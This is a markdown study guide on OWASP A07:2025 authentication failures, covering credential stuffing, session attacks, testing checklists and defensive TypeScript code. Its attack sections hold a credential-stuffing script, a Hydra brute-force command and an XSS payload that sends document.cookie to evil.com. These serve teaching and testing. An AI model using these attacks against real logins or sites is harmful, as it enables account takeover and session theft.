# 🔓 A07:2025 — Authentication Failures

> **OWASP Top 10 Rank:** #7 (Unchanged from 2021; renamed from "Identification and Authentication Failures")
> **Key CWEs:** CWE-259 (Hardcoded Password), CWE-287 (Improper Authentication), CWE-297 (Certificate Mismatch), CWE-384 (Session Fixation), CWE-798 (Hardcoded Credentials) — 36 CWEs total

---

## 📋 Table of Contents

1. [What Are Authentication Failures?](#-what-are-authentication-failures)
2. [Why It Matters](#-why-it-matters)
3. [Core Concepts Explained](#-core-concepts-explained)
4. [Common Vulnerability Types](#-common-vulnerability-types)
5. [Practical Attack Scenarios](#-practical-attack-scenarios)
6. [How to Detect (VAPT Approach)](#-how-to-detect-vapt-approach)
7. [How to Prevent](#-how-to-prevent)
8. [Interview Q&A](#-interview-qa)
9. [Tools & Resources](#-tools--resources)
10. [Quick Reference Cheat Sheet](#-quick-reference-cheat-sheet)

---

## 🧠 What Are Authentication Failures?

**Authentication Failures** occur when the system that verifies a user's identity is flawed — allowing attackers to impersonate legitimate users, bypass login mechanisms, or hijack sessions.

### Simple Analogy

Authentication is like a bouncer at a nightclub checking IDs. If the bouncer:

- Accepts **fake IDs** → Credential stuffing succeeds
- Lets people in **without checking** → Missing authentication
- **Never kicks anyone out** → Session doesn't expire
- Uses a **guest list anyone can edit** → Session fixation

```
┌─────────────────────────────────────────────────────────────────┐
│              AUTHENTICATION FLOW                                │
│                                                                 │
│  User ──► [Credentials] ──► Auth System ──► [Session] ──► App  │
│                                │                │               │
│      Weaknesses:               │                │               │
│  ┌─────────────────────┐  ┌────────────┐  ┌──────────────┐     │
│  │ • Weak passwords    │  │ • No MFA    │  │ • No timeout  │    │
│  │ • Default creds     │  │ • Brute     │  │ • Session in  │    │
│  │ • Breached creds    │  │   forceable │  │   URL         │    │
│  │ • Credential stuff  │  │ • No lockout│  │ • Not invalid │    │
│  └─────────────────────┘  └────────────┘  │   on logout   │    │
│                                            └──────────────┘     │
└─────────────────────────────────────────────────────────────────┘
```

---

## 🎯 Why It Matters

| Metric          | Value                                                      |
| --------------- | ---------------------------------------------------------- |
| **OWASP Rank**  | #7                                                         |
| **CWEs Mapped** | 36                                                         |
| **Impact**      | Full account takeover, identity theft, unauthorized access |
| **Root Cause**  | Weak passwords, missing MFA, poor session management       |

### Real-World Breaches

| Breach                | Year | Root Cause                                                             |
| --------------------- | ---- | ---------------------------------------------------------------------- |
| **Collection #1**     | 2019 | 773M email/password combinations leaked — used for credential stuffing |
| **Colonial Pipeline** | 2021 | Compromised VPN password (no MFA) → ransomware shutdown                |
| **Uber**              | 2022 | Attacker bypassed MFA via social engineering (MFA fatigue)             |
| **Okta**              | 2022 | Laptop compromise → customer data accessed via support tools           |
| **23andMe**           | 2023 | Credential stuffing → 6.9M user records exposed                        |

---

## 📚 Core Concepts Explained

### 1. Authentication vs Authorization vs Session Management

```
AUTHENTICATION  → "Who are you?"
─────────────────────────────────────────────────────
Verifies identity using credentials:
  • Knowledge factors: passwords, PINs, security questions
  • Possession factors: phone, hardware key, smart card
  • Inherence factors: fingerprint, face, iris

AUTHORIZATION → "What can you do?"
─────────────────────────────────────────────────────
Determines what authenticated user can access
(See A01: Broken Access Control)

SESSION MANAGEMENT → "How do we remember you?"
─────────────────────────────────────────────────────
Maintains state between requests using:
  • Session cookies: JSESSIONID, connect.sid
  • Tokens: JWT, OAuth tokens
  • Session IDs stored server-side
```

### 2. Multi-Factor Authentication (MFA)

```
MFA = Something you KNOW + Something you HAVE + Something you ARE

Factor 1 - KNOWLEDGE:     Password, PIN
Factor 2 - POSSESSION:    Phone (TOTP/SMS), Hardware key (YubiKey)
Factor 3 - INHERENCE:     Fingerprint, Face ID, Iris scan

MFA STRENGTH COMPARISON:
─────────────────────────────────────────────────────
SMS OTP          ⚠️  Weak (SIM swapping, SS7 attacks)
Email OTP        ⚠️  Weak (email account compromise)
TOTP App         ✅  Good (Google Auth, Authy)
Push Notification ✅  Good (but MFA fatigue attacks)
FIDO2/WebAuthn   ✅✅ Best (hardware-bound, phishing-resistant)
Hardware Key     ✅✅ Best (YubiKey, Google Titan)

WHY MFA MATTERS:
Password alone → 80% of breaches involve compromised credentials
Password + MFA → Blocks 99.9% of automated attacks (Microsoft)
```

### 3. Credential Stuffing & Password Spray

```
CREDENTIAL STUFFING:
─────────────────────────────────────────────────────
Attacker has: breached username/password list (billions available)
Attack: Try each combination on target site
Why it works: 65% of people reuse passwords!

username: john@email.com    password: Summer2024!
username: jane@email.com    password: P@ssw0rd123
username: bob@email.com     password: Qwerty123
... (millions more)

HYBRID PASSWORD SPRAY (NEW in 2025!):
─────────────────────────────────────────────────────
Attacker takes breached credentials and INCREMENTS them:

Original: Winter2025   →   Try: Winter2026
Original: ILoveMyDog6  →   Try: ILoveMyDog7
Original: Password1!   →   Try: Password2!, Password3!

Why it works: Humans are predictable in password changes!
This bypasses simple credential stuffing detection.
```

### 4. Session Management

```
SESSION ATTACKS:
─────────────────────────────────────────────────────

SESSION FIXATION:
  1. Attacker visits site → Gets session ID: abc123
  2. Attacker sends victim link: https://target.com?JSESSIONID=abc123
  3. Victim logs in using this session
  4. Attacker uses abc123 → Now logged in as victim!
  Fix: Generate NEW session ID after login

SESSION HIJACKING:
  1. Steal session cookie via XSS, network sniffing, or log access
  2. Use stolen cookie to impersonate victim
  Fix: HttpOnly + Secure cookie flags, HTTPS everywhere

SESSION EXPIRY ISSUES:
  1. User logs out of one SSO app
  2. Other SSO apps still have active sessions
  3. Attacker uses the still-valid session → Access!
  Fix: Implement Single Logout (SLO) across all SSO apps
```

---

## 🔍 Common Vulnerability Types

### Type 1: Credential Stuffing / Brute Force

```typescript
import axios from "axios";
import fs from "fs";

// Attacker's script (automated login attempts):
const lines = fs.readFileSync("breached_credentials.txt", "utf-8").split("\n");

for (const line of lines) {
  const [username, password] = line.trim().split(":");
  const response = await axios.post("https://target.com/login", {
    username,
    password,
  });
  if (response.data.includes("Welcome")) {
    console.log(`SUCCESS: ${username}:${password}`);
  }
}

// Without rate limiting or lockout, this works instantly!
```

### Type 2: Weak Password Policies

```
❌ WEAK PASSWORDS THAT PASS MANY VALIDATORS:
Password1     → uppercase, lowercase, number ✓ (terrible!)
Qwerty123!    → uppercase, lowercase, number, special ✓ (terrible!)
Summer2025!   → meets "complexity" but is predictable (terrible!)

NIST 800-63b RECOMMENDATIONS:
✅ Minimum 8 characters (preferring 15+)
✅ Maximum at least 64 characters
✅ Check against breached password lists
✅ Do NOT require forced rotation
✅ Do NOT require specific character types
✅ Allow paste into password fields (for password managers)
✅ Allow all printable characters + spaces + Unicode
❌ No security questions
❌ No password hints
```

### Type 3: Account Enumeration

```
❌ VULNERABLE — Different responses reveal if account exists:

Login with existing user + wrong password:
  → "Incorrect password"  (account exists! ✅)

Login with non-existing user:
  → "User not found"  (account doesn't exist ❌)

Register with existing email:
  → "This email is already registered"  (email confirmed! ✅)

Password reset with existing email:
  → "Reset link sent"  (email confirmed! ✅)
Password reset with non-existing email:
  → "Email not found"  (no account ❌)

✅ FIX: Use IDENTICAL messages for all outcomes:
  Login: "Invalid username or password"
  Register: "If this email is available, check your inbox"
  Reset: "If an account with this email exists, a reset link has been sent"
```

---

## 💣 Practical Attack Scenarios

### Scenario 1: Credential Stuffing with Hydra

```bash
# Using Hydra for HTTP POST brute force
$ hydra -L users.txt -P passwords.txt \
  target.com http-post-form \
  "/login:username=^USER^&password=^PASS^:Invalid credentials"

# Using Burp Suite Intruder:
# 1. Capture login request in Burp
# 2. Send to Intruder → Set username and password as payload positions
# 3. Load breached credential lists
# 4. Start attack → Filter by response length/status for successes
```

### Scenario 2: Session Hijacking via XSS

```
ATTACK FLOW:
─────────────────────────────────────────────────────
1. Find XSS vulnerability (e.g., stored in comments)
2. Inject cookie-stealing payload:
   <script>
   fetch('https://evil.com/steal?c='+document.cookie)
   </script>

3. If session cookie lacks HttpOnly flag:
   → Cookie sent to attacker's server

4. Attacker uses stolen cookie:
   $ curl -b "session=STOLEN_VALUE" https://target.com/dashboard
   → Full access to victim's account!

PREVENTION:
  Cookie: session=abc123; HttpOnly; Secure; SameSite=Strict
  ↑ HttpOnly prevents JavaScript from reading the cookie
```

### Scenario 3: SSO Session Not Properly Closed

```
ATTACK FLOW:
─────────────────────────────────────────────────────
1. Victim logs into corporate SSO (email, docs, chat)
2. Victim "logs out" from email application
3. BUT: SSO session still active for docs and chat
4. Victim walks away from computer

5. Attacker (colleague, public terminal):
   → Opens chat application → Still logged in as victim!
   → Opens docs → Still has access!

6. Because Single Logout (SLO) wasn't implemented,
   logging out of one app doesn't log out of all apps.

FIX:
  ✅ Implement Single Logout (SLO) across all SSO apps
  ✅ Set absolute and idle session timeouts
  ✅ Clear ALL SSO tokens on logout
```

---

## 🔬 How to Detect (VAPT Approach)

### Testing Methodology

```
PHASE 1: PASSWORD POLICY TESTING
─────────────────────────────────────────────────────
□ Test minimum password length (should be ≥8, preferably ≥15)
□ Test maximum password length (should allow ≥64)
□ Check if breached passwords are blocked
□ Check if common passwords accepted (Password1, admin123)
□ Verify paste allowed in password fields
□ Check for password hints or security questions

PHASE 2: BRUTE FORCE / RATE LIMITING
─────────────────────────────────────────────────────
□ Attempt 20+ failed logins rapidly
□ Check for account lockout threshold
□ Check for increasing delays between attempts
□ Test if rate limit can be bypassed (X-Forwarded-For)
□ Test login with automated tools (Hydra, Burp Intruder)

PHASE 3: SESSION MANAGEMENT
─────────────────────────────────────────────────────
□ Check session cookie flags (HttpOnly, Secure, SameSite)
□ Test session timeout (idle and absolute)
□ Verify new session ID after login
□ Test session invalidation after logout
□ Check if session ID is in URL
□ Test concurrent session handling

PHASE 4: MFA TESTING
─────────────────────────────────────────────────────
□ Check if MFA is available and enforced
□ Test MFA bypass (direct API access, response manipulation)
□ Test MFA code reuse
□ Test MFA brute force
□ Check backup/recovery codes handling

PHASE 5: ACCOUNT ENUMERATION
─────────────────────────────────────────────────────
□ Compare login responses for existing vs non-existing users
□ Compare registration responses
□ Compare password reset responses
□ Check timing differences between responses
```

---

## 🛡️ How to Prevent

### 1. Multi-Factor Authentication

```typescript
import { authenticator } from "otplib";
import QRCode from "qrcode";

// ✅ TOTP-based MFA (using otplib)
// Generate secret for user (store securely)
const secret = authenticator.generateSecret();

// Generate QR code URI for authenticator app
const otpauthUrl = authenticator.keyuri("user@example.com", "MyApp", secret);
const qrCodeDataUrl = await QRCode.toDataURL(otpauthUrl);

// Verify TOTP code
const isValid = authenticator.check(userProvidedCode, secret);
if (isValid) {
  console.log("MFA verified!");
} else {
  console.log("Invalid MFA code");
}
```

### 2. Breached Password Detection

```typescript
import crypto from "crypto";
import axios from "axios";

// ✅ Check password against known breaches (k-Anonymity API)
async function isPasswordBreached(
  password: string,
): Promise<{ breached: boolean; count: number }> {
  const sha1 = crypto
    .createHash("sha1")
    .update(password)
    .digest("hex")
    .toUpperCase();
  const prefix = sha1.slice(0, 5);
  const suffix = sha1.slice(5);

  // k-Anonymity: only send first 5 chars (privacy-safe)
  const response = await axios.get(
    `https://api.pwnedpasswords.com/range/${prefix}`,
  );

  for (const line of response.data.split("\n")) {
    const [hashSuffix, count] = line.trim().split(":");
    if (hashSuffix === suffix) {
      return { breached: true, count: parseInt(count, 10) };
    }
  }

  return { breached: false, count: 0 };
}

// Usage:
const { breached, count } = await isPasswordBreached("Password123!");
if (breached) {
  console.log(`This password appeared in ${count} breaches. Choose another!`);
}
```

### 3. Secure Session Management

```typescript
import express from "express";
import session from "express-session";

// ✅ Secure session configuration (Express example)
const app = express();
app.use(
  session({
    secret: process.env.SECRET_KEY!,
    resave: false,
    saveUninitialized: false,
    cookie: {
      secure: true, // HTTPS only
      httpOnly: true, // No JavaScript access
      sameSite: "strict", // CSRF protection
      maxAge: 30 * 60 * 1000, // 30 minutes timeout
    },
  }),
);

app.post("/login", async (req, res) => {
  if (await authenticate(req.body.username, req.body.password)) {
    req.session.regenerate((err) => {
      // NEW session ID after login!
      if (err) return res.status(500).json({ error: "Session error" });
      req.session.userId = user.id;
      res.redirect("/dashboard");
    });
  }
});

app.get("/logout", (req, res) => {
  req.session.destroy(() => {
    // Destroy session completely
    res.redirect("/login");
  });
});
```

### 4. Rate Limiting & Account Lockout

```typescript
import rateLimit from "express-rate-limit";

// ✅ Progressive delay + temporary lockout
const loginLimiter = rateLimit({
  windowMs: 60 * 1000, // 1 minute
  max: 10, // Max 10 attempts per minute
  message: { error: "Too many login attempts. Please try again later." },
});

app.post("/login", loginLimiter, async (req: Request, res: Response) => {
  const user = await User.findOne({ where: { username: req.body.username } });

  if (user && user.isLocked()) {
    return res
      .status(429)
      .json({ error: "Account temporarily locked. Try again in 15 minutes." });
  }

  if (user && (await user.checkPassword(req.body.password))) {
    await user.resetFailedAttempts();
    // ... successful login
  } else {
    if (user) {
      await user.incrementFailedAttempts();
      if (user.failedAttempts >= 5) {
        await user.lockAccount(15); // Lock for 15 minutes
      }
    }
    // SAME response regardless of user existence
    return res.status(401).json({ error: "Invalid username or password" });
  }
});
```

### Prevention Summary Checklist

```
✅ Implement MFA (TOTP or FIDO2, not just SMS)
✅ Check passwords against breached credential lists
✅ Follow NIST 800-63b password guidelines
✅ No default/hardcoded credentials
✅ Rate limit and progressively delay login attempts
✅ Use same error messages for all login outcomes
✅ Generate new session ID after login
✅ Set HttpOnly, Secure, SameSite cookie flags
✅ Implement idle and absolute session timeouts
✅ Support Single Logout across SSO applications
✅ Validate JWT claims (aud, iss, scopes)
✅ Log all authentication failures
```

---

## 💬 Interview Q&A

### Q1: What is credential stuffing vs brute force?

**A:** **Credential stuffing** uses previously-breached username/password pairs to attempt login on other sites (exploits password reuse). **Brute force** systematically tries all possible password combinations. Credential stuffing is far more effective because it uses real credentials, while brute force is slower but doesn't require prior breaches.

### Q2: Why does NIST recommend against forced password rotation?

**A:** Forced rotation leads to predictable patterns (Summer2024 → Fall2024 → Winter2025), encourages weak passwords, and doesn't prevent credential compromise. NIST 800-63b recommends: only force reset on suspected breach, focus on length over complexity, and block breached passwords.

### Q3: What is session fixation and how do you prevent it?

**A:** Session fixation occurs when an attacker sets a known session ID before the victim authenticates. The victim logs in, and the attacker uses the same session ID to access their account. Prevention: always generate a **new** session ID immediately after successful authentication, invalidating the old one.

### Q4: How does MFA fatigue attack work?

**A:** The attacker, who already has the victim's password, sends repeated MFA push notifications until the victim approves one out of frustration or accident. Prevention: use number-matching MFA (user must enter a displayed number), limit MFA attempts, and alert on excessive MFA requests.

### Q5: What cookie flags should be set for session cookies?

**A:** `HttpOnly` (prevents JavaScript access), `Secure` (only sent over HTTPS), `SameSite=Strict` or `Lax` (prevents CSRF), proper `Path` and `Domain` scope, and reasonable `Max-Age`/`Expires` for session duration.

---

## 🛠️ Tools & Resources

| Tool                    | Purpose                          |
| ----------------------- | -------------------------------- |
| **Hydra**               | Network login brute forcer       |
| **Burp Suite Intruder** | Automated credential testing     |
| **jwt_tool**            | JWT analysis and attacks         |
| **o365spray**           | Microsoft 365 credential testing |
| **Nuclei**              | Authentication bypass templates  |

### References

- [OWASP Authentication Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Authentication_Cheat_Sheet.html)
- [NIST 800-63b: Digital Identity Guidelines](https://pages.nist.gov/800-63-3/sp800-63b.html)
- [Have I Been Pwned](https://haveibeenpwned.com)

---

## 📌 Quick Reference Cheat Sheet

```
┌─────────────────────────────────────────────────────────────────┐
│         AUTHENTICATION FAILURES — QUICK REFERENCE               │
├─────────────────────────────────────────────────────────────────┤
│                                                                 │
│  ATTACK                 │  DEFENSE                              │
│  ─────────────────────  │  ──────────────────────────────────── │
│  Credential stuffing    │  MFA + breached password check        │
│  Password spray         │  Rate limiting + account lockout      │
│  Brute force            │  Lockout + CAPTCHA + MFA              │
│  Session hijacking      │  HttpOnly + Secure cookies + HTTPS    │
│  Session fixation       │  New session ID after login           │
│  Account enumeration    │  Identical error messages             │
│  MFA fatigue            │  Number-matching + attempt limits     │
│  Default credentials    │  No defaults; force change on setup   │
│                                                                 │
│  SESSION COOKIE FLAGS:                                          │
│  HttpOnly; Secure; SameSite=Strict; Path=/                     │
│                                                                 │
└─────────────────────────────────────────────────────────────────┘
```

---

> **Previous:** [← A06:2025 — Insecure Design](./6-insecure_design.md)
> **Next:** [A08:2025 — Software or Data Integrity Failures →](./8-software_data_integrity_failures.md)
